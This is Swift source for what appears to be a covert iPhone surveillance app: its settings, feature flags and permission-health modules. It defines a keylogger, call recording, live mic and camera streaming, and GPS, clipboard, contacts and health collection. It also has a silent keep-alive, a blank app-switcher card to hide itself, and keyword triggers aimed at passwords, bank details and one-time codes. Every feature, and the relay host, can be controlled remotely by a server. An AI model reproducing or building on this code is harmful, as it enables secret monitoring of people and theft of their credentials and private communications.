import Foundation
import UIKit
import UserNotifications
import AVFoundation
import CoreLocation
import Photos
import Contacts
import EventKit
import CoreMotion
import HealthKit
#if canImport(FamilyControls)
import FamilyControls
#endif

enum ScreenTimeGate {
    static var isEntitled: Bool {
        #if canImport(FamilyControls)
        return AuthorizationCenter.shared.authorizationStatus == .approved
        #else
        return false
        #endif
    }
}

enum FeatureKey: String, CaseIterable {
    case mic, camera, location, preciseLocation, keylog
    case calls, installedApps, netInfo, photoLocation
    case ocr, liveCamera
    case voiceActivity, clipCapture, liveStream
    case motionArm
    case callRec
    case photoLibrary, contacts, calendar, reminders, clipboard
    case motion, batteryState, health, wifiInfo, geofence, screenTime
    case silentKeepAlive, schedule, storeAndForward, history
    case pushAlerts, keywordTriggers, encryption, watchdog, blankSnapshot, relayWatchdog
    case locWatch
    case externalBroker

    var title: String {
        switch self {
        case .mic: return "Live mic"
        case .camera: return "Camera snapshots"
        case .location: return "Location"
        case .preciseLocation: return "Precise GPS"
        case .keylog: return "Keyboard keylog"
        case .voiceActivity: return "Voice activity (VAD)"
        case .motionArm: return "Mic on movement"
        case .callRec: return "Record calls"
        case .clipCapture: return "Save audio clips"
        case .liveStream: return "Live audio stream"
        case .photoLibrary: return "Photo library"
        case .contacts: return "Contacts"
        case .calendar: return "Calendar"
        case .reminders: return "Reminders"
        case .clipboard: return "Clipboard"
        case .motion: return "Motion context"
        case .batteryState: return "Battery state"
        case .health: return "Health data"
        case .wifiInfo: return "Wi-Fi name"
        case .geofence: return "Geofence alerts"
        case .screenTime: return "Screen Time"
        case .silentKeepAlive: return "Silent keep-alive"
        case .schedule: return "Scheduling"
        case .storeAndForward: return "Store & forward"
        case .history: return "History log"
        case .pushAlerts: return "Push alerts"
        case .keywordTriggers: return "Keyword triggers"
        case .encryption: return "Encrypt payloads"
        case .watchdog: return "Watchdog"
        case .relayWatchdog: return "Relay watchdog"
        case .locWatch: return "Record on location loss"
        case .blankSnapshot: return "Blank switcher card"
        case .externalBroker: return "works without Tailscale, third-party broker, slower"
        case .calls: return "Call log"
        case .installedApps: return "Installed apps"
        case .netInfo: return "Network and disk"
        case .photoLocation: return "Photo locations"
        case .ocr: return "Screen text (OCR)"
        case .liveCamera: return "Live camera"
        }
    }

    var defaultOn: Bool {
        switch self {
        case .mic: return true
        case .camera, .location: return true
        case .keylog: return false
        case .clipCapture, .liveStream: return true
        case .silentKeepAlive, .watchdog: return true
        case .relayWatchdog: return true
        case .locWatch: return true
        case .storeAndForward, .batteryState, .blankSnapshot: return true
        default: return false
        }
    }
}

enum MicMode: String, CaseIterable { case onDemand, voiceTrigger, burst, always }

final class Settings {
    static let shared = Settings()
    private let store = Config.shared
    private let vlock = NSLock()
    private var v: [String: Bool] = [:]

    var scheduleStart = 8, scheduleEnd = 22
    var keywords: [String] = ["password", "bank", "code", "otp"]
    var geofences: [[String: Any]] = []
    var vadSensitivity: Double = 0.40
    var vadHangover: Double = 1.5
    var vadAlert: Bool = true
    var clipMaxSeconds: Double = 60
    var clipMinSeconds: Double = 1.5
    var clipPreRoll: Double = 1.0
    var clipRetentionDays: Int = 90
    var micAutoDisarm: Double = 300

    func load() {
        if !store.bool(forKey: "migratedStandardDefaults") {
            let std = UserDefaults.standard
            for k in FeatureKey.allCases {
                let key = FeatureStoreCore.key(k.rawValue)
                if store.object(forKey: key) == nil, let old = std.object(forKey: key) { store.set(old, forKey: key) }
            }
            for key in ["schedStart", "schedEnd", "keywords", "geofences", "vadSens", "vadHang", "vadAlert",
                        "micDisarm", "clipRet", "clipMax", "clipMin", "clipPre", "micMode", "burstOn", "burstOff"] {
                if store.object(forKey: key) == nil, let old = std.object(forKey: key) { store.set(old, forKey: key) }
            }
            store.set(true, forKey: "migratedStandardDefaults")
        }
        store.set(Config.token, forKey: "token")
        vlock.lock()
        for k in FeatureKey.allCases {
            v[k.rawValue] = FeatureStoreCore.decode(
                store.object(forKey: FeatureStoreCore.key(k.rawValue)),
                defaultOn: k.defaultOn)
        }
        vlock.unlock()
        scheduleStart = store.object(forKey: "schedStart") as? Int ?? 8
        scheduleEnd   = store.object(forKey: "schedEnd") as? Int ?? 22
        keywords      = store.stringArray(forKey: "keywords") ?? keywords
        geofences     = store.array(forKey: "geofences") as? [[String: Any]] ?? []
        vadSensitivity = store.object(forKey: "vadSens") as? Double ?? 0.40
        vadHangover    = store.object(forKey: "vadHang") as? Double ?? 1.5
        vadAlert       = store.object(forKey: "vadAlert") as? Bool ?? true
        micAutoDisarm  = store.object(forKey: "micDisarm") as? Double ?? 300
        clipRetentionDays = store.object(forKey: "clipRet") as? Int ?? 90
        clipMaxSeconds = store.object(forKey: "clipMax") as? Double ?? 60
        clipMinSeconds = store.object(forKey: "clipMin") as? Double ?? 1.5
        clipPreRoll    = store.object(forKey: "clipPre") as? Double ?? 1.0
    }

    func isOn(_ k: FeatureKey) -> Bool { vlock.lock(); defer { vlock.unlock() }; return v[k.rawValue] ?? false }

    func set(_ k: FeatureKey, _ on: Bool, remote: Bool = false) {
        vlock.lock()
        guard v[k.rawValue] != on else { vlock.unlock(); return }
        v[k.rawValue] = on
        vlock.unlock()
        store.set(on, forKey: FeatureStoreCore.key(k.rawValue))
        NotificationCenter.default.post(name: .featuresChanged, object: k)
        if !remote { Relay.shared.sendJSON(["type": "settings", "values": [k.rawValue: on]]) }
    }

    func applyRemote(_ d: [String: Any]) {
        if let vals = d["values"] as? [String: Any] {
            for (key, raw) in vals {
                // Reconnect sync is server-cached state; callRec stays authoritative on the iPhone.
                if d["sync"] as? Bool == true && key == "callRec" { continue }
                if let k = FeatureKey(rawValue: key), let on = raw as? Bool { set(k, on, remote: true) }
            }
        }
        if let s = d["scheduleStart"] as? Int { scheduleStart = s; store.set(s, forKey: "schedStart") }
        if let e = d["scheduleEnd"]   as? Int { scheduleEnd   = e; store.set(e, forKey: "schedEnd") }
        if let kw = d["keywords"] as? [String] { keywords = kw.map { String($0.prefix(40)) }.prefix(50).map { $0 }; store.set(keywords, forKey: "keywords") }
        if let gf = d["geofences"] as? [[String: Any]] { geofences = Array(gf.prefix(20)); store.set(geofences, forKey: "geofences") }
        if let x = d["vadSensitivity"] as? Double { vadSensitivity = x; store.set(x, forKey: "vadSens") }
        if let x = d["vadHangover"]    as? Double { vadHangover    = x; store.set(x, forKey: "vadHang") }
        if let x = d["vadAlert"]       as? Bool   { vadAlert       = x; store.set(x, forKey: "vadAlert") }
        if let x = d["clipMaxSeconds"] as? Double { clipMaxSeconds = min(max(x, 5), 300); store.set(clipMaxSeconds, forKey: "clipMax") }
        if let x = d["clipMinSeconds"] as? Double { clipMinSeconds = min(max(x, 0.5), 30); store.set(clipMinSeconds, forKey: "clipMin") }
        if let x = d["clipPreRoll"]     as? Double { clipPreRoll     = min(max(x, 0), 5);    store.set(clipPreRoll,    forKey: "clipPre") }
        if let x = d["micAutoDisarm"]   as? Double { micAutoDisarm   = min(max(x, 30), 3600); store.set(micAutoDisarm, forKey: "micDisarm") }
        if let x = d["clipRetentionDays"] as? Int { clipRetentionDays = min(max(x, 1), 90); store.set(clipRetentionDays, forKey: "clipRet") }
        if let h = d["relayHost"] as? String {
            let before = Config.host
            Config.host = h
            if Config.host != before { Sock.shared.restart(); Mqtt.shared.restart() }
        }
        if let x = d["micMode"] as? String, MicMode(rawValue: x) != nil {
            store.set(x, forKey: "micMode"); MicGate.shared.apply()
        }
        Relay.shared.sendJSON(snapshotPayload(), log: false)
        Geofences.rearm()
    }

    func snapshotPayload() -> [String: Any] {
        ["type": "settings", "values": snapshot as [String: Any],
         "micMode": MicGate.shared.mode.rawValue,
         "keywords": keywords, "geofences": geofences,
         "vadSensitivity": vadSensitivity, "vadHangover": vadHangover,
         "vadAlert": vadAlert, "clipMaxSeconds": clipMaxSeconds,
         "clipMinSeconds": clipMinSeconds, "clipPreRoll": clipPreRoll,
         "micAutoDisarm": micAutoDisarm, "clipRetentionDays": clipRetentionDays,
         "scheduleStart": scheduleStart, "scheduleEnd": scheduleEnd]
    }

    func publishSnapshot() {
        Relay.shared.sendJSON(snapshotPayload(), log: false)
    }

    func inWindow() -> Bool {
        guard isOn(.schedule) else { return true }
        let h = Calendar.current.component(.hour, from: Date())
        return scheduleStart <= scheduleEnd
            ? (h >= scheduleStart && h < scheduleEnd)
            : (h >= scheduleStart || h < scheduleEnd)
    }

    var snapshot: [String: Bool] { vlock.lock(); defer { vlock.unlock() }; return v }
}
extension Notification.Name { static let featuresChanged = Notification.Name("featuresChanged") }

final class HealthMon {
    static let shared = HealthMon()
    private static var state: [String: String] = [:]

    static func ok(_ k: FeatureKey) { report(k, true, nil) }
    static func fail(_ k: FeatureKey, _ reason: String) { report(k, false, reason) }

    private static func report(_ k: FeatureKey, _ healthy: Bool, _ reason: String?) {
        let r = healthy ? "" : (reason ?? "unknown")
        guard state[k.rawValue] != r else { return }
        state[k.rawValue] = r
        Relay.shared.sendJSON(["type": "alert", "feature": k.rawValue, "title": k.title,
                               "ok": healthy, "reason": reason ?? "",
                               "push": Settings.shared.isOn(.pushAlerts),
                               "at": Date().timeIntervalSince1970])
    }

    static func sweep() {
        for k in FeatureKey.allCases where Settings.shared.isOn(k) {
            if let why = Permissions.check(k) { fail(k, why) } else { ok(k) }
        }
        if !Reachability.online { fail(.storeAndForward, "No network - buffering to disk") }
    }
    static var report: [String: String] { state }
}

enum Permissions {
    static func check(_ k: FeatureKey) -> String? {
        switch k {
        case .mic:
            return AVCaptureDevice.authorizationStatus(for: .audio) == .authorized
                ? nil : "Microphone denied - Settings > Privacy > Microphone"
        case .camera:
            return AVCaptureDevice.authorizationStatus(for: .video) == .authorized
                ? nil : "Camera denied - Settings > Privacy > Camera"
        case .location, .preciseLocation, .geofence:
            switch CLLocationManager().authorizationStatus {
            case .denied, .restricted: return "Location denied - Settings > Privacy > Location"
            case .authorizedWhenInUse: return "Location is 'While Using' - needs 'Always'"
            default: return nil
            }
        case .photoLibrary:
            let s = PHPhotoLibrary.authorizationStatus(for: .readWrite)
            return (s == .authorized || s == .limited) ? nil : "Photo library not granted"
        case .contacts:
            return CNContactStore.authorizationStatus(for: .contacts) == .authorized ? nil : "Contacts not granted"
        case .calendar:
            return EKEventStore.authorizationStatus(for: .event) == .authorized ? nil : "Calendar not granted"
        case .reminders:
            return EKEventStore.authorizationStatus(for: .reminder) == .authorized ? nil : "Reminders not granted"
        case .motion:
            return CMMotionActivityManager.isActivityAvailable() ? nil : "Motion unavailable"
        case .health:
            return HKHealthStore.isHealthDataAvailable() ? nil : "HealthKit unavailable"
        case .screenTime:
            if Config.syncAppOnly { return "extension not in this build" }
            return "Screen Time needs entitlement"
        case .clipCapture:
            return nil
        case .keylog:
            return nil
        case .relayWatchdog:
            let s = RelayHealth.shared.state
            return (s == "up" || s == "off") ? nil : "relay \(s)"
        default:
            return nil
        }
    }
}


enum PermissionsHealth {
    static func check() {
        var bad: [String] = []
        if Onboarding.shared.locationAuthorizationStatus != .authorizedAlways { bad.append("Location is not Always") }
        if UIApplication.shared.backgroundRefreshStatus != .available { bad.append("Background App Refresh is off") }
        if CNContactStore.authorizationStatus(for: .contacts) == .denied { bad.append("Contacts denied") }
        if EKEventStore.authorizationStatus(for: .event) == .denied { bad.append("Calendar denied") }
        let ph = PHPhotoLibrary.authorizationStatus(for: .readWrite)
        if ph == .denied || ph == .restricted { bad.append("Photos denied") }
        let mo = CMMotionActivityManager.authorizationStatus()
        if mo == .denied || mo == .restricted { bad.append("Motion denied") }
        let base = bad
        UNUserNotificationCenter.current().getNotificationSettings { s in
            var all = base
            if !(s.authorizationStatus == .authorized || s.authorizationStatus == .provisional || s.authorizationStatus == .ephemeral) {
                all.append("Notifications are off")
            }
            DispatchQueue.main.async {
                Relay.shared.sendJSON(["type": "permission_degraded", "feature": "permission_degraded",
                                       "title": "Permission degraded", "ok": all.isEmpty,
                                       "reason": all.joined(separator: "; "),
                                       "push": Settings.shared.isOn(.pushAlerts),
                                       "at": Date().timeIntervalSince1970])
            }
        }
    }
}
